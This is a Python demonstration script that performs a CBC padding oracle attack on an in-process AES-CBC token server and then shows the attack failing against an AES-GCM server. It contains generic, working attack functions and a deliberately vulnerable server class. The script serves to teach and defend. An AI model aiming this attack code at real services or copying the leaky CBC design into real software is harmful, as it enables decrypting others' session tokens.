"""
CBC padding oracle attack, end to end.

A "server" encrypts a session token with AES-128-CBC and hands it to the
client. When the client sends a token back, the server decrypts it and
tells the client (through an error message, a status code or a timing
difference) whether the PKCS#7 padding was valid.

That one bit of information is enough to decrypt the whole token without
the key, using about 128 guesses per byte on average.

The script then repeats the attack against a fixed server that uses
AES-GCM (authenticated encryption). Any tampered token fails
authentication before padding is ever looked at, so the oracle never
leaks anything and the attack fails.

Everything runs locally against an in-process object. Nothing goes over
the network.
"""

from __future__ import annotations

import sys
from dataclasses import dataclass, field

from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad, unpad

BLOCK = 16
SECRET = b"user=aisyah;role=admin;session=7f3c9a1e;exp=2026-12-31"


class AttackFailed(Exception):
    """Raised when the oracle never confirms a guess (i.e. there is no leak)."""


# --------------------------------------------------------------------------
# Servers
# --------------------------------------------------------------------------


@dataclass
class VulnerableServer:
    """AES-CBC with PKCS#7. Leaks whether padding is valid. DO NOT copy this."""

    key: bytes = field(default_factory=lambda: get_random_bytes(16))
    queries: int = 0

    def issue_token(self, plaintext: bytes) -> bytes:
        iv = get_random_bytes(BLOCK)
        ct = AES.new(self.key, AES.MODE_CBC, iv).encrypt(pad(plaintext, BLOCK))
        return iv + ct

    def check_token(self, token: bytes) -> bool:
        """The oracle. In a real app this is e.g. HTTP 500 vs HTTP 403."""
        self.queries += 1
        iv, ct = token[:BLOCK], token[BLOCK:]
        try:
            unpad(AES.new(self.key, AES.MODE_CBC, iv).decrypt(ct), BLOCK)
            return True
        except ValueError:
            return False


@dataclass
class FixedServer:
    """AES-GCM. Ciphertext is authenticated, so tampering is rejected up front."""

    key: bytes = field(default_factory=lambda: get_random_bytes(16))
    queries: int = 0

    def issue_token(self, plaintext: bytes) -> bytes:
        nonce = get_random_bytes(12)
        ct, tag = AES.new(self.key, AES.MODE_GCM, nonce=nonce).encrypt_and_digest(plaintext)
        return nonce + ct + tag

    def check_token(self, token: bytes) -> bool:
        self.queries += 1
        nonce, ct, tag = token[:12], token[12:-16], token[-16:]
        try:
            AES.new(self.key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
            return True
        except ValueError:
            return False


# --------------------------------------------------------------------------
# Attack
# --------------------------------------------------------------------------


def recover_block(oracle, prev: bytes, block: bytes) -> bytes:
    """
    Recover the plaintext of one CBC block using only the padding oracle.

    CBC decryption: P = D(C) XOR prev. We can't compute D(C) (that needs the
    key), but we control `prev`. Work from the last byte backwards: find the
    forged prev byte that makes the server see valid padding, and D(C) for
    that byte follows from it.
    """
    intermediate = bytearray(BLOCK)  # D(block), recovered byte by byte

    for pad_val in range(1, BLOCK + 1):
        idx = BLOCK - pad_val
        forged = bytearray(BLOCK)
        # Bytes we've already solved get set so they decrypt to pad_val.
        for j in range(idx + 1, BLOCK):
            forged[j] = intermediate[j] ^ pad_val

        for guess in range(256):
            forged[idx] = guess
            if not oracle(bytes(forged) + block):
                continue
            if pad_val == 1:
                # False positive check: the plaintext might have ended in
                # \x02\x02 (or \x03\x03\x03...) by chance. Changing the byte
                # before it breaks that case but not a real \x01.
                forged[idx - 1] ^= 0xFF
                still_valid = oracle(bytes(forged) + block)
                forged[idx - 1] ^= 0xFF
                if not still_valid:
                    continue
            intermediate[idx] = guess ^ pad_val
            break
        else:
            raise AttackFailed(f"no valid padding found for byte {idx}")

    return bytes(i ^ p for i, p in zip(intermediate, prev, strict=True))


def padding_oracle_attack(oracle, token: bytes, on_block=None) -> bytes:
    """Decrypt an IV||ciphertext token using only `oracle(token) -> bool`."""
    if len(token) % BLOCK or len(token) < 2 * BLOCK:
        raise AttackFailed("token is not IV + whole CBC blocks")

    blocks = [token[i:i + BLOCK] for i in range(0, len(token), BLOCK)]
    recovered = b""
    for i in range(1, len(blocks)):
        plain = recover_block(oracle, blocks[i - 1], blocks[i])
        recovered += plain
        if on_block:
            on_block(i, len(blocks) - 1, plain)
    return unpad(recovered, BLOCK)


# --------------------------------------------------------------------------
# Demo
# --------------------------------------------------------------------------


def main() -> int:
    print("=== Part 1: vulnerable server (AES-CBC + padding error leak) ===\n")
    server = VulnerableServer()
    token = server.issue_token(SECRET)
    print(f"token the client receives: {token.hex()}")
    print("attacker has: the token + a yes/no 'is the padding valid?' oracle")
    print("attacker does NOT have: the key\n")

    def show(i, total, plain):
        print(f"  block {i}/{total} recovered: {plain!r}  (queries so far: {server.queries})")

    recovered = padding_oracle_attack(server.check_token, token, on_block=show)
    print(f"\nrecovered plaintext: {recovered.decode()}")
    print(f"matches secret:      {recovered == SECRET}")
    print(f"oracle queries:      {server.queries} "
          f"(~{server.queries / len(recovered):.0f} per byte)\n")

    print("=== Part 2: fixed server (AES-GCM, authenticated encryption) ===\n")
    fixed = FixedServer()
    gcm_token = fixed.issue_token(SECRET)
    # Even handing the attacker a CBC-shaped slice gives them nothing: every
    # forged token fails the GCM tag check, so the oracle always says "no".
    try:
        padding_oracle_attack(fixed.check_token, gcm_token[: (len(gcm_token) // BLOCK) * BLOCK])
        print("attack succeeded?! (this should not happen)")
        return 1
    except AttackFailed as e:
        print(f"attack failed as expected: {e}")
        print(f"oracle queries spent:     {fixed.queries} (every one answered 'invalid')")
    return 0


if __name__ == "__main__":
    sys.exit(main())
